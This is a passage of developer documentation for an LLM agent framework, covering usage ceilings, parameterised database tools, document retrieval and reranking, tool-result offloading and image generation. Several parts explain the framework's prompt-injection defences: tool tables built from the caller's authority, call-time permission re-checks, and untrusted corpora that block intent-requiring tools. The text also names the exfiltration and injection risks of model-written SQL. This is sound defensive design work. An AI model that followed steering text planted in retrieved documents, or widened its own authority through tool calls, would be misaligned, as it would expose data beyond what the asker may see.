workload of short turns against a large shared prefix should pass an estimate that includes
the prefix size.

### Reading the ceiling before you hit it

```lisp
(ceiling:remaining-tokens ledger)   ; => 48800
(ceiling:remaining-calls  ledger)   ; => 19
(ceiling:affordable-p ledger 1200)  ; => T
```

Render *"you have N left this month"* from these. A ceiling you can only discover by hitting
it is not much of a ceiling.

### Refusals are hard, and deliberately so

```lisp
(let ((tn (turn:run-chain chain effect (turn:make-turn input "en"))))
  (if (turn:turn-halted tn)
      (render-refusal (turn:turn-note tn))   ; say so, in the user's language
      (render-reply (turn:turn-reply tn))))
```

There is **no silent degradation** anywhere in this design — no quiet switch to a cheaper
model when the budget runs low. Unpredictable output quality is a compliance problem in a
regulated-adjacent product, not merely a worse experience, so the failure mode is a legible
refusal that a caller can distinguish from an answer without parsing text.

### Metering, and why the agent needs no database

```lisp
(ceiling:usage-report ledger)
;; => ((:principal "user-42" :group "acme" :model "claude-x" :means "search"
;;      :input 900 :output 300 :at 3960000123) ...)
```

Per model, per **(user, group)** — a single org-level counter answers neither *what does this
tier cost us* nor *what did this group consume*. Return this **in-band** with your reply and
write it into your own ledger. That is what keeps the agent free of a database credential;
had the agent written to a store, the credential cost would have been paid anyway.

### Still open

**Rate limiting** beyond the per-session call cap — a refused caller can ask for another
session, and stopping that is your minting decision.

The **prompt-injection posture** of #90 that used to be listed here has landed: `agent-means-for`
assembles the tool table from the caller's authority, `grant-permit-fn` turns a signed grant into
the predicate it needs, and `act` re-checks at call time, so a means the caller may not use is
absent rather than filtered by prompt. See §11 for the shape. #90 remains open for its other
halves (co-hosting postures, service-contract details).

## 11. Let an agent answer questions from your database (`#400`, ADR-0002)

The obvious reading is generated SQL: hand the model your schema and let it write the query.
**Don't.** The pattern is **a means per query, parameterised** — the model *selects* a question and
supplies arguments; it never composes the query.

```lisp
(defun %one-required-string (name description)
  (let ((prop (make-hash-table :test 'equal))
        (props (make-hash-table :test 'equal))
        (schema (make-hash-table :test 'equal)))
    (setf (gethash "type" prop) "string"
          (gethash "description" prop) description)
    (setf (gethash name props) prop)
    (setf (gethash "type" schema) "object"
          (gethash "properties" schema) props
          (gethash "required" schema) (vector name))
    schema))

;; ONE registration serves every caller. The asker is closed over by the host, not
;; supplied by the model.
(defun register-data-means (agent asker)
  (actor:register-means
   agent "contacts-at-company"
   "Find contacts at a company, limited to what the asker may see."
   (lambda (args)
     (let ((company (gethash "company" args)))
       (format nil "~{~A~^, ~}"
               ;; a FIXED query shape; the value binds (mnemosyne/query returns
               ;; (values sql params) and asserts that in its own suite)
               (my-app:contacts-for :asker asker :company company))))
   :schema (%one-required-string "company" "The company name to search for.")
   :capability "read:contacts"))
```

Four properties follow, and each is one generated SQL does not have:

| property | why |
|---|---|
| **A knowable blast radius** | the runnable set is `agent-means-for`, enumerable at runtime. With generated SQL it is whatever the model emits |
| **Authorization as an argument** | the asker is supplied by the *host* and is not in the schema, so a model cannot widen its own authority by choosing arguments |
| **An audit trail that means something** | `:tool-call` carries the means name and its arguments — what was *intended*, not just what ran |
| **Evidence for what to build next** | the logs say which questions are actually asked, and which means deserve an index |

**A means the caller may not use is absent from the tool table, not filtered afterwards.** Pass a
permit — `(ceiling:grant-permit-fn grant)` turns a signed grant into one — and it travels to both
halves of the loop: the table the model is shown, and the check at the moment of use.

```lisp
(actor:run-turn agent question :permit (ceiling:grant-permit-fn grant))
```

`act` re-checks at call time as well as at advertisement time, because a model can name a tool it
was never offered — from its training, from an injected instruction, from a stale history.

> **`run-turn` gained `:permit` in pre-publication issue 400.** Before that it took none and passed none, so a
> capability-bearing means — which is what this whole pattern recommends — was invisible and
> uninvocable through the framework's main entry point, and an app could only reach one by driving
> `deliberate` and `act` by hand. Found by writing this section's example and watching the turn
> loop refuse the means the section recommends. `run-turn-through` and a delegated sub-agent carry
> it too; a subtask that silently lost the permit would be the same hole one level down.

**The arguments are checked before the means runs (#987).** A call that does not fit the means's
`:schema` is not run, and the model is told every problem, by path, so it can call again. The user is
not asked about such a call, and the app's `:allow` and `:confirm` functions do not see it.

- **What is checked**, at every level of nested objects and arrays: `type`, `required`, `properties`,
  `items`, `additionalProperties: false`, `enum`, `nullable`, `minLength`, `maxLength`, `minItems`,
  `maxItems`, `minimum`, `maximum`, `exclusiveMinimum` and `exclusiveMaximum`.
- **What is not:** `pattern`, `format`, `anyOf`, `$ref` and the other keywords. The model is shown them and
  nothing enforces them, so the means has to. `(praxeon/llm:unenforced-declarations schema)` lists
  them for a schema.
- **A schema that is only known at run time**, such as one made from a database's tables, is a hash table
  like any other. When it changes, for example after a migration, give the means the new one with
  `(actor:replace-means-schema agent "contacts-at-company" schema)`. The next request carries it, and a call
  that was held for the user's decision is checked against it when the user approves.
- **A means that reads loose arguments itself** is registered with `:check-arguments nil`. `generate-image` is
  one.

A valid argument is still only what the model chose. Whether the caller may see that company is the query's
question, as above.

**Why not generated SQL, stated plainly:** it is three surfaces at once — exfiltration (the model
reads what the *schema* permits, not what the *asker* permits), injection (the prompt is
attacker-reachable wherever user content enters context), and unbounded cost (a join nobody
predicted). None is mitigated by prompting; all three are mitigated by the model not writing the
query. A single `query` means taking a structured `(:select …)` is the same problem in
parentheses: data is not the safety property, *a fixed shape with bound values* is.

The reasoning, the rejected alternatives (including a read-only replica with row-level security)
and the ordering against #138's semantic-search seam are in
[`docs/adr/0002-data-access-through-means.md`](adr/0002-data-access-through-means.md).

## 12. Search an app's documents (`praxeon/retrieval`, #138)

`praxeon/retrieval` searches an app's documents, exactly or by similarity, and returns each
passage with where it came from. It runs on Postgres with pgvector, or on SQLite (#369), so an
app can offer the same search offline. Load `praxeon/retrieval` and use the package of the same
name. What differs on SQLite is listed at the end of this section's setup, under **On SQLite**.

**Once per Postgres database**, a role with CREATE privilege on the database (on a managed cluster, the
administrator) installs the extension: `CREATE EXTENSION vector;`. praxeon never runs that
itself. `ensure-schema` checks for it and signals `praxeon/conditions:vector-extension-missing`,
naming the database, when it is absent.

**At startup**, make a store and a corpus for each set of documents searched together:

```lisp
(defparameter *embedder*        ; NIL when none is configured: exact search still works
  (handler-case (praxeon/llm:make-embedding-provider-from-env)
    (praxeon/conditions:no-embedding-provider () nil)))

(defparameter *store*
  (praxeon/retrieval:make-chunk-store connection :dimensions 1024 :ensure t))

(defparameter *terms* (praxeon/retrieval:make-corpus *store* "terms"))
```

- One store is one table, `praxeon_chunks` by default, holding every corpus. A corpus is only a
  name, so making one runs no SQL, and an app can create corpora at runtime (one per community,
  one per persona) without a deploy.
- `:dimensions` is the embedding width of the model the app uses. `ensure-schema` compares it
  with the table, and signals `embedding-width-changed` when a new model has another width. The
  `recreate-embedding-column` restart empties the column at the new width, for every corpus in
  the table, and the next `embed-pending` fills it again.
- Statements on one connection run one at a time. An app that ingests while it serves searches
  gives each its own store, on its own connection, naming the same table.

**Hand in the app's sections**, built with `make-section`:

| key | meaning |
|---|---|
| `:id` | the section's stable id in the app |
| `:document-id`, `:document-version` | its document, and the app's version of it (or NIL) |
| `:locator` | where it sits, as a reader cites it: a clause number or a heading |
| `:locale`, `:locale-role` | its language, and `:source` for an original or `:derived` for a translation |
| `:derived-from` | for a translation, the id of the section it translates |
| `:source-fingerprint` | for a translation, `(section-fingerprint original-text)` of the original it was made from |
| `:text` | the section's text |

```lisp
(praxeon/retrieval:sync-corpus *terms* all-sections)           ; at boot
(praxeon/retrieval:sync-document *terms* "doc-7" doc-sections) ; when an operator saves doc-7
(praxeon/retrieval:embed-pending *terms* *embedder*)           ; when there is an embedder
```

A sync makes the corpus hold exactly the sections it was given, and removes the rest in its
scope. Unchanged sections are not touched, so running it at every boot is cheap. It needs no
embedder. `embed-pending` embeds whatever has no embedding from the current model (`:document` limits
it to one document), which
includes everything after a model change. Syncs on one corpus run one at a time, across processes
as well (a Postgres advisory lock; on SQLite, SQLite's own write lock). `embed-pending` and
`contextualize-pending` take that lock only to read a batch and to write it, and call the
provider with it released, so a sync of a document does not wait for a rebuild that takes
minutes (#1194). A chunk a sync changes during the call is not written, and is done on the next
run. Two runs of `embed-pending` or `contextualize-pending` on one corpus still run one at a time,
under a second lock that syncs do not take, so they never pay for the same chunks twice. Do not
call either inside `with-corpus-lock`: that takes the two locks in the opposite order to a run,
which could deadlock, so it signals an error (#1200).

**On SQLite** the store takes a SQLite connection the same way, and every function above behaves
the same, with these differences:

- There is no extension to install and no width check on the table. The embedding is stored as
  single floats in a BLOB, the precision pgvector stores, and a vector of the wrong width is
  refused when it is written. A store written before #425 kept it as text; `ensure-schema`
  re-encodes those rows in place, 500 to a transaction, keeping every chunk's fingerprints, so
  nothing is embedded again. Until it has run, the text form is still read.
- Similarity is computed in Lisp: the store reads every chunk of the corpus that the current
  model embedded, one at a time, computes each cosine distance, and keeps the nearest. That is
  the same exact scan the Postgres store does, done outside the database. Measured at width 1024
  on one Linux laptop (#425): a median of 20 ms a query at 2,400 chunks a corpus, 84 ms at
  10,000 and 424 ms at 50,000, where Postgres took 8 ms and 32 ms at the first two (#306). A
  chunk whose stored embedding cannot be compared (corrupt, or a distance that is not finite) is
  left out and counted in a warning.
- The distances are summed in double precision in Lisp, not as pgvector sums them, so two chunks
  whose distances differ by about 1e-7 or less can come back in either order on the two
  backends. Re-encoding a store's text embeddings as single floats can move such a pair too.
- BM25 scores are computed in Lisp from the numbers the database returns, because SQLite has a
  logarithm only in builds that include its math functions.
- `retrieve-exact` matches case-insensitively for the ASCII letters A to Z only. SQLite's
  `LOWER` does not fold other letters, so "É" does not match "é" there.
- Two processes syncing the same database are serialised by SQLite's write lock, not by a
  per-corpus lock, so a sync of one corpus also waits for a sync of another. A sync that waits
  longer than mnemosyne's busy timeout (`mnemosyne/conn:*sqlite-busy-timeout-ms*`, 5 seconds)
  fails with a `mnemosyne/conn:db-error` and writes nothing.

**Search:**

```lisp
(praxeon/retrieval:retrieve-exact *terms* "refund")                 ; no embedder involved
(praxeon/retrieval:retrieve-similar *terms* *embedder* "when is my refund" :limit 5)
```

Both return a `retrieval-result`: the passages, and whether the result is `complete` or
`truncated`. Exact search is truncated when more than `:limit` chunks matched. Similarity
search compares the query with every chunk of the corpus embedded by the same model, and it is
truncated only when some chunks have no such embedding yet (`truncated-pending` says how many).
Each passage carries its `provenance`: corpus, document and version, section, locator, locale,
and for a translation whether it was made from the current original (`:current`,
`:older-original` or `:unknown`). A search never returns another corpus's chunks.

**Keyword and hybrid search (#316):**

```lisp
(praxeon/retrieval:retrieve-keyword *terms* "error TS-999" :locale "en")         ; BM25, no embedder
(praxeon/retrieval:retrieve-hybrid *terms* *embedder* "error TS-999 on renewal" :locale "en")
```

`retrieve-keyword` ranks chunks by BM25, computed by praxeon in one SQL statement, so it works
on any Postgres without an extension. A sync writes each chunk's terms with the chunk. The
tokenizer lowercases, keeps an identifier such as `TS-999` or `PRAXEON_EMBED_MODEL` whole as
well as in parts, and drops the stop words of the chunk's locale (English only so far;
`register-stop-words` adds a language). `:locale` chooses the stop words dropped from the query.
Chunks synced before this existed, or indexed by an older tokenizer, make the result `truncated`
with reason `:not-indexed` until `index-pending` writes their terms; `ingest` calls it.

`retrieve-hybrid` takes up to 150 candidates from each search (`*hybrid-candidates*`) and merges
the two rankings by reciprocal rank fusion, which uses only ranks. A chunk found by both appears
once. Each passage's `passage-score` is its fused score, higher being better; `passage-distance`
is NIL. The result is `truncated` while any chunk lacks an embedding or its terms.

`passage-scores` is a plist of what each step gave the chunk (#1506): `:vector`, the cosine
distance, where lower is better, and `:keyword` (BM25), `:fused` and `:reranked`, where higher is
better. A step that did not run, or that did not return the chunk, has no entry.

`:filters` restricts `retrieve-hybrid` to some of the corpus (#1506). It is a plist of `:document`,
`:section` and `:locale`, each a string or a list of strings, and a chunk has to pass every one
given: `:filters '(:document ("doc-7" "doc-9") :locale "en")`. Both searches apply it before they
take their candidates. It does not change a chunk's BM25 score.

To choose between them on the app's own documents, `evaluate-retrieval` takes a list of
`make-eval-question`s, each a query and the sections that answer it, and reports figures for
each strategy (`:similar`, `:keyword`, `:hybrid`) over the top `:k` passages:

```lisp
(praxeon/retrieval:evaluate-retrieval *terms* *embedder*
  (list (praxeon/retrieval:make-eval-question :query "error TS-999" :document-id "doc-7"
                                              :section-id "4.2"))
  :k 20 :locale "en")
;; => ((:strategy :similar :k 20 :questions 1 :hits 0 :recall 0 :section-recall 0.0d0
;;      :mrr 0.0d0 :ndcg 0.0d0 :incomplete 0) ...)
```

- `:hits` counts the questions with at least one answering section in the top `:k`, and
  `:recall` is `:hits` over `:questions`.
- `:section-recall`, `:mrr` and `:ndcg` (#1460) are the means over the questions of recall@k,
  reciprocal rank and nDCG@k, each from 0 to 1. They are computed by
  `praxeon/retrieval/metrics`, which is Coalton. A section counts once, however many of its
  chunks were returned.
- `:incomplete` counts the questions whose result was `truncated`. Such a figure was taken
  before the corpus was fully embedded or indexed.

**A labelled set in a file (#1460).** `load-eval-questions` reads a JSON Lines file, one
question per line, naming every section that answers it:

```json
{"question": "when is my payout sent", "relevant": [{"document": "handbook", "section": "payouts"}, {"document": "handbook", "section": "disputes"}]}
```

Blank lines are skipped. A line that is not such an object signals `invalid-eval-question`,
which gives the line number and not the line's text. Relevance is by section, not by chunk, so
a labelled set stays valid when the corpus is re-chunked, for example while a chunker's settings
are being tuned. `praxeon/tests/fixtures/retrieval-eval/questions.jsonl` is a small example,
and the tests assert each strategy's figures on it.

Every ranked passage records the step that ranked it in `passage-stage`:
- `:vector` from `retrieve-similar`;
- `:keyword` from `retrieve-keyword`;
- `:fused` from `retrieve-hybrid`;
- `:reranked` when a reranker ordered the result.

`retrieve-exact` and `retrieve-whole` do not rank, and their passages say NIL.

**Answer quality is a separate, offline measurement.** The figures above are about retrieval:
whether the right sections come back. Whether the model's answer is faithful to them, and
relevant to the question, is judged by a model, and a model judge's scores vary between runs,
so it is not part of CI. The plan in #1460 is to run RAGAS periodically against a local
OpenAI-compatible server as the judge, for example llama.cpp's `llama-server`, with nothing
leaving the machine:

- Set `RAGAS_DO_NOT_TRACK=true`, which turns off RAGAS's usage telemetry.
- Point the judge and the embeddings at the local server's base URL, not at a hosted API.
- Where the models are already on disk, `HF_HUB_OFFLINE=1` stops Hugging Face libraries from
  looking for updates.
- Feed it the questions from the labelled set, the passages `retrieve` returned for each, and
  the agent's answers. Keep the scores with the run's date, the model names and the corpus's
  chunker id, so that two runs can be compared.

This has not been run in this repository yet. The settings to pass a judge model to RAGAS differ
between RAGAS versions, so take them from the documentation of the version installed.

`passage->ctx-item` turns a passage into a context item, and takes a function that writes the
text the model reads, so the app decides how a citation looks.

**A corpus is untrusted by default (#907).** A document can carry text written to steer the
model, so `make-corpus` takes `:untrusted`, default T. Every passage a retrieve function returns
carries its corpus's value in `passage-untrusted`, and `passage->ctx-item` copies it to the
context item (pass `:untrusted` to override it). While an untrusted item is in the prompt, the
agent refuses a means registered `:requires-user-intent t` (a means held for confirmation can be
held with a warning instead; see [`confirm.md`](confirm.md), "After untrusted content"), and
`register-corpus-search`
registers its means `:untrusted` for such a corpus, so a search refuses those means for the rest
of the turn. For a corpus of the app's own documents, pass `:untrusted nil` to `make-corpus`.

**Whole or searched, by the corpus's size (#316).** `retrieve` is the call to make when the app
does not care how a corpus is searched. It follows the corpus's `:strategy`:

- `:whole` returns every chunk in document order (`retrieve-whole`), for the app to put in the
  prompt before a cache marker. The query and `:limit` are not used.
- `:hybrid` returns `retrieve-hybrid` with `:limit` (default 20) and `:locale`, or
  `retrieve-keyword` when the embedder is NIL.
- `:auto`, the default, is `:whole` while the corpus is smaller than `:whole-limit` estimated
  tokens (200,000 by default, `*whole-limit*`) and `:hybrid` from then on.

Anthropic's article on contextual retrieval advises putting a knowledge base smaller than about
200,000 tokens in the prompt rather than searching it. The right limit for an app depends on its
chat model's context window and on what each query may cost, since a cached prompt is still paid
for at the cache-read price on every call, so `make-corpus` takes `:whole-limit`.

Each sync measures the corpus (`corpus-size`: its characters divided by four) and reports the
size and the strategy in `sync-report-size` and `sync-report-strategy`.
`corpus-effective-strategy` says which one `retrieve` follows now. When an `:auto` corpus
changes strategy, the sync logs it once through `aion/log`, with the corpus name and its size.

**A context for each chunk (#316).** A chunk often cannot be understood on its own: "it is sent
on the first business day" does not say what is sent. When a `:hybrid` corpus has a
contextualizer, a chat model writes one or two sentences placing each chunk in its document, and
those sentences are put before the chunk's text when it is embedded and when its BM25 terms are
written. The passage a reader or the model sees is still the chunk's own text; the context is in
`passage-context`.

```lisp
(defparameter *docs*
  (praxeon/retrieval:make-corpus
   *store* "docs"
   :contextualizer (praxeon/retrieval:make-contextualizer
                    (praxeon/llm:make-provider-from-env :role :contextualize))))

(praxeon/retrieval:sync-document *docs* "doc-7" doc-sections)
(praxeon/retrieval:contextualize-pending *docs* :ledger ledger) ; does nothing while :whole
(praxeon/retrieval:embed-pending *docs* *embedder*)             ; embeds context and text
(praxeon/retrieval:retrieve *docs* *embedder* "error TS-999 on renewal" :locale "en")
```

- Each context is one chat call. The whole document comes first in the prompt and carries the
  cache marker, so on a provider with a prompt cache a document is read in full once and from
  the cache for its other chunks. `contextualize-pending` works through one document at a time
  for that reason.
- A context depends on the whole document. A sync that changes, adds, removes or reorders any
  section of a document makes every context of that document stale, so documents that change
  often cost more. Changing the contextualizer's provider, model, `:instruction` or `:max-tokens`
  makes every context stale. A new context makes the chunk's embedding stale, and
  `embed-pending` embeds it again; `ingest` writes contexts before embedding.
- `:ledger`, a `praxeon/ceiling` ledger, bounds the calls: each is charged to it, with its
  cache-read and cache-write counts, and a call it cannot afford signals
  `praxeon/ceiling:budget-exhausted` before it is made. The contexts written before that are
  kept, and the next run carries on.
- `contextualize-pending` returns the number written and, as a second value, `:done`,
  `:no-contextualizer`, `:whole` or `:backfill-not-started`.
- **An app's own prompt, or its own contexts (#1195).** The built-in prompt gives the model the
  document and the chunk's text only, so two identical chunks in one document get the same
  question. `make-contextualizer` takes `:context-function`, a function of the document's text
  and a plist describing the chunk: `:document-id`, `:locale`, `:section-id`, `:locator`,
  `:sub-locator`, `:section-index`, `:chunk-index`, `:position` (its place in the document, from
  0) and `:text`. It returns either the context itself, a string, written without calling the
  model, or a list of messages, sent to the provider in place of the built-in ones. Anything
  else, or an empty context, signals `deliberation-failure` and writes nothing for that chunk.
  `:version` is required with it: a string the app changes whenever the function's output would
  change. It goes into `contextualizer-id`, so a new version makes every context stale. A
  function cannot be fingerprinted, so a changed function under an unchanged version leaves the
  old contexts looking current.

**When an `:auto` corpus grows past its limit**, the next `contextualize-pending` has every chunk
to do, and every chunk is embedded again. That backfill is the one large cost of this design. An
app can avoid it by saying at the start that the corpus will be large, with `:strategy :hybrid`
or `:expected-tokens`, so chunks get their context from the first sync. An app can also make the
corpus with `:backfill :explicit`, so that the backfill waits until the app calls
`(start-backfill corpus)`; that is recorded in the database, so it holds for every process.

**Reranking (#316).** A reranker reads the query and each candidate passage together and scores
the passage, which orders candidates better than either search does, at the cost of one more
call per query. `retrieve-hybrid` and `retrieve` take `:reranker`: the first 150 merged
candidates (`:rerank-candidates`, `*rerank-candidates*`) are reordered by it before `:limit` is
taken, and each passage's `passage-score` is then the reranker's. What the reranker reads for a
passage is its context and text, as embedded. A `:whole` corpus is not reranked.

```lisp
(defparameter *reranker*            ; NIL when none is configured
  (handler-case (praxeon/llm:make-reranker-from-env)
    (praxeon/conditions:no-reranker () nil)))

(praxeon/retrieval:retrieve *docs* *embedder* "error TS-999 on renewal" :reranker *reranker*)
(praxeon/retrieval:register-corpus-search agent *docs* *embedder* render :reranker *reranker*)
```

The first backend is Voyage's rerank endpoint: `PRAXEON_RERANK_IMPL=voyage`, a key in
`PRAXEON_RERANK_API_KEY` or `PRAXEON_VOYAGE_API_KEY`, and the model in `PRAXEON_RERANK_MODEL` or
`PRAXEON_VOYAGE_RERANK_MODEL` (default `rerank-2.5`). A role's own
`PRAXEON_<ROLE>_RERANK_<SETTING>` comes first, as for embeddings. There is no default reranker.
Requests never ask Voyage to shorten a document, and are split to stay within 1,000 documents
and the model's tokens per request.

A reranker can also run on your own machine or network, served by Hugging Face's Text Embeddings
Inference (#1456). `PRAXEON_RERANK_IMPL=tei` uses it at `PRAXEON_TEI_BASE_URL` (default
`http://127.0.0.1:3000`, its own default address). No key or model setting is needed: the server
ranks with the model it was started with, for example
`text-embeddings-router --model-id ibm-granite/granite-embedding-reranker-english-r2`. A key, when
the server was started with `--api-key`, goes in `PRAXEON_RERANK_API_KEY` or
`PRAXEON_TEI_API_KEY`.

Requests post `query` and `texts` to `<base>/rerank`. They send `truncate: false`, so the server
refuses a document longer than the model takes instead of scoring only its beginning, and at most
32 documents per request, the server's default `--max-client-batch-size`.

llama.cpp's `llama-server` can serve a reranker too (#1222). Start it with `--reranking` and a
reranker model in GGUF form, and set `PRAXEON_RERANK_IMPL=llama-cpp`. The address is
`PRAXEON_RERANK_BASE_URL`, then `PRAXEON_LLAMA_CPP_BASE_URL`, and defaults to
`http://127.0.0.1:8080`, llama-server's own default. `PRAXEON_LLAMA_CPP_BASE_URL` is also the
llama-cpp chat backend's setting, so when the reranker is a separate server from the chat model,
name it in `PRAXEON_RERANK_BASE_URL`. No key or model setting is needed. A key, when the server was
started with `--api-key`, goes in `PRAXEON_RERANK_API_KEY` or `PRAXEON_LLAMA_CPP_API_KEY`.
llama-server answers the same request as Text Embeddings Inference, in the same format, so the
backend is the same class, `praxeon/llm:tei-reranker`. llama-server ignores `truncate`, but it does
not truncate a reranker's input either: an input longer than its batch size is refused. The
offline service's reranker is Text Embeddings Inference, as the maintainer ruled on #1456; this
backend is for an app that already runs llama-server.

Whether contexts are worth their cost on an app's documents is a measurement, not a default.
Build one corpus with a contextualizer and one without, sync the same sections into both, and
compare `evaluate-retrieval` on each. praxeon writes no contexts unless the app gives a corpus a
contextualizer. The same holds for a reranker: `evaluate-retrieval :reranker` adds a
`:reranked` configuration beside `:similar`, `:keyword` and `:hybrid`, and no search is reranked
unless the app passes one.

**Let an agent search.** `register-corpus-search` gives an agent a means that searches one
corpus:

```lisp
(praxeon/retrieval:register-corpus-search
 agent *terms* *embedder*
 (lambda (passage)                    ; the text the model reads for one passage
   (format nil "[~A] ~A"
           (praxeon/retrieval:provenance-locator (praxeon/retrieval:passage-provenance passage))
           (praxeon/retrieval:passage-text passage)))
 :name "search-terms"
 :description "Search the terms and conditions. Returns clauses with their numbers."
 :on-result (lambda (query result) (remember-what-was-shown query result)))
```

- The model passes a `query`, and a `match` of `"meaning"` (the default, through `retrieve`) or
  `"words"` (through `retrieve-exact`, every word required). With a NIL embedder only a search by
  words is offered, and the schema has no `match`.
- The model reads the passages in the order the search returned them, each as the function
  writes it, and one sentence when the result is truncated: more matches than `:limit`, or parts
  of the corpus a search by meaning could not consider yet. It never sees a passage's distance. For a corpus
  whose strategy is `:whole`, a search by meaning returns the whole corpus; an app with such a
  corpus usually puts it in the prompt instead of offering a search.
- `:on-result` is called with the query and the `retrieval-result` before the model sees
  anything, so the app can keep the provenance it cites from. `:limit` and `:capability` are
  optional; a failed search reaches the caller as `means-failure`, as any means does.

**Search over HTTP (`praxeon/retrieval-http`, #1506).** A client outside the image can search a
corpus and see why each chunk was returned. Load `praxeon/retrieval-http`, make a handler, and give
it to `praxeon/web`'s `make-app`, `start` or `serve-forever` as `:retrieve`. The app then answers
`POST /api/retrieve`:

```lisp
(praxeon/web:serve-forever
 :surface :service
 :conversation-key #'signed-in-user-id  :make-agent #'agent-for
 :retrieve (praxeon/retrieval-http:make-retrieval-handler
            (list (praxeon/retrieval-http:make-served-corpus "terms" *terms* *embedder*
                                                             :reranker *reranker*))))
```

A request is authenticated as the app's other routes are: here by whatever `signed-in-user-id`
reads, such as a cookie, and with `:grant-verifier` by an open session:

```sh
curl -H 'Content-Type: application/json' -H 'Authorization: Session ID' \
  -d '{"query": "error TS-999 on renewal", "corpus": "terms", "k": 5, "filters": {"locale": "en"}}' \
  https://app.example.com/api/retrieve
# {"corpus":"terms","stages":["vector_distance","bm25","fused","reranker"],"searched_everything":true,
#  "chunks":[{"id":"e23a95...","document":"doc-7","section":"4.2","locator":"§4.2","sub_locator":null,
#    "locale":"en","text":"...",
#    "scores":{"vector_distance":0.21,"bm25":3.4,"fused":0.032,"reranker":0.97}}, ...]}
```

| Field | |
|---|---|
| `query` | Required. At most 4096 characters. |
| `corpus` | Required. A name the app serves. |
| `k` | The most chunks to return, from 1 to 50; 10 when it is not given. |
| `locale` | Chooses the stop words dropped from the query for the keyword search. |
| `filters` | `document`, `section` and `locale`, each a string or an array of at most 32 strings. |

- `chunks` are in final order. `stages` lists the scores this search computes. A chunk that has no
  entry for one of them was not among that stage's candidates; it is never given a zero. In
  `vector_distance` lower is better, and in the others higher is better.
- `searched_everything` is false while some chunk that passes the filters has no embedding or terms.
- It always runs `retrieve-hybrid`, also for a corpus whose strategy is `:whole`, which has no scores.
- **Who may call it.** It gives out the corpus's text, so `make-app` refuses `:retrieve` without
  `:grant-verifier` or `:conversation-key`. A request without an open session gets 401, and one
  without a key 403. To let each caller search only some corpora, pass `make-retrieval-handler` a
  function of the corpus's name and the caller (the session's grant, or the key) in place of the
  list. It returns the served corpus, or NIL.
- **An error** is `{"error": "a_code", "message": "..."}`. 400 `field_invalid` has the field's name in
  `field`, for example `filters.document`; a field it does not know is refused too. 404
  `corpus_not_found` is the same for a corpus that does not exist and one this caller may not search.
  A body over 65536 octets is 413. A model server that fails is 502, and the database 503.
- At most four searches run at once (`:concurrency`), and one more gets 503 `busy`.
- With a connection pool, give `make-served-corpus` a function in place of the corpus. It is called
  with a function, which it calls with a corpus over a connection it has taken from the pool.
- The limits are `*max-k*`, `*default-k*`, `*max-query-characters*`, `*max-filter-values*` and
  `*max-body-octets*` in `praxeon/retrieval-http`.

Similarity is an exact scan of one corpus in this first build, with no vector index. Measured on
Postgres 18.6 with pgvector 0.8.6 at 1024 dimensions: about 8 ms for a corpus of 2,400 sections
and 32 ms for 10,000 (`praxeon/bench/retrieval-scan.lisp` repeats the measurement).

## 13. Keep large tool results out of the prompt (#319)

A tool result stays in the conversation, and so in the prompt, for every later step. In an agent
that fetches pages or runs queries, results soon make up most of what each step sends.
`offload-tool-results` keeps every result in a result store and lets the agent read back the
part it needs:

```lisp
(praxeon/actor:offload-tool-results
 agent (praxeon/results:make-memory-result-store)
 :conversation "conv-42"        ; results are kept and erased under this id
 :threshold 2000                ; estimated tokens; a larger result goes in as a stand-in
 :clear-budget 60000            ; optional: clear older results once the prompt passes this
 :keep-recent 3                 ; the last three results are never cleared
 :never-clear '("get-order"))   ; nor is any result of these means
```

- A result over `:threshold` goes into the conversation as a **stand-in**: the tool's name, its
  arguments, the result's size, its first lines and a handle such as `res-0a1b2c3d4e5f6a7b`.
- The agent gets a means, `read-result`, which takes the handle and returns a range of lines, a
  range of characters, or the lines that contain a string. What it returns is the stored text
  exactly, never a summary, so anything the agent quotes is what the tool said. A range larger
  than `*read-result-max-characters*` (16,000) is refused with its size, not cut.
- With `:clear-budget`, once the messages a step sends pass the budget, older results are
  replaced by short stand-ins **in what is sent**, oldest first, until the messages are at most
  `:clear-target` (half the budget by default). `agent-history`, the record, still holds them,
  and a cleared result can still be read by its handle. The cleared results stay cleared, so the
  start of the prompt stays the same from one step to the next and a provider's prefix cache
  keeps working; it changes only when a new batch is cleared.
- `(praxeon/actor:forget-agent-results agent)` erases the conversation's stored results. A
  fetched page or a record can hold personal data (#150).
- `praxeon/results-db` keeps results in a database through mnemosyne, for an app that keeps its
  conversations: `(praxeon/results-db:make-db-result-store connection-or-pool :ensure t)`.

**Nothing here is on by default**, and the numbers above are only an example. The maintainer's
rule is that a setting becomes a default only when a measurement with a real model shows the
task still succeeds with it. `praxeon/bench/tool-results.lisp` runs a tool-heavy task under each
configuration and reports task success, input tokens and the share a prefix cache could reuse;
pass `:provider` to run it with a real model. With its scripted model, which knows the task,
the figures on WSL2 Linux were:

```
20 tasks of 6 pages, seed 316, scripted model; tokens are estimates and the cache is simulated
configuration    succeeded  input tokens   cached share
full              20 of  20         613060        71.5%
offload           20 of  20          85479        77.4%
clear             20 of  20         256960        30.0%
```

The scripted model's success says that the tools make the answer reachable, not that a model
finds it. The clearing row shows a setting to avoid: when each result is about half the budget,
a batch runs after almost every result, and each batch changes the start of the prompt, so the
cached share falls.

## 14. Let an agent create images (`praxeon/image`, #758)

`praxeon/image` gives an agent the means `generate-image`. The model calls it with a prompt and,
optionally, a shape (`square`, `portrait`, `landscape`) and a quality (`low`, `medium`,
`high`). The image goes to your app, never to the model: a means returns a string to the model,
and the bytes are yours to store and serve. Praxeon keeps nothing.

```lisp
(ql:quickload :praxeon/image)

(praxeon/image:register-openai-image
 agent
 :api-key (user-openai-key user)          ; the user's key first; omit to read the environment
 :on-image (lambda (image)
             ;; IMAGE is an IMAGE-RESULT: its octets, media type, revised prompt, size, quality.
             (let ((id (store-image! (praxeon/image:image-result-octets image)
                                     (praxeon/image:image-result-media-type image))))
               ;; What you return is shown to the model as the image's reference, or NIL.
               id)))
```

`register-openai-image` returns the means' name, or NIL when there is no key, in which case it
registers nothing. Use it rather than `register`, so an agent never has a means that can only
fail. With no `:api-key` it reads `PRAXEON_OPENAI_API_KEY`, then the deprecated
`PRAXEON_IMAGE_API_KEY`, which logs a warning the first time it supplies the key; an `:api-key`
you pass is used even when it is NIL. An `:api-key` of `""` is no key either: nothing
is registered, and a warning is logged, because it usually means the app's key setting is blank.
`PRAXEON_IMAGE_MODEL` and `PRAXEON_IMAGE_BASE_URL` override the model (default
`gpt-image-2.5-flare`) and the endpoint.

**Bounding what an image costs.** Pass `:qualities` to choose which qualities the model may ask
for, and `:default-quality` and `:default-size` for a call that names none:

```lisp
(praxeon/image:register-openai-image
 agent :on-image #'store-image!
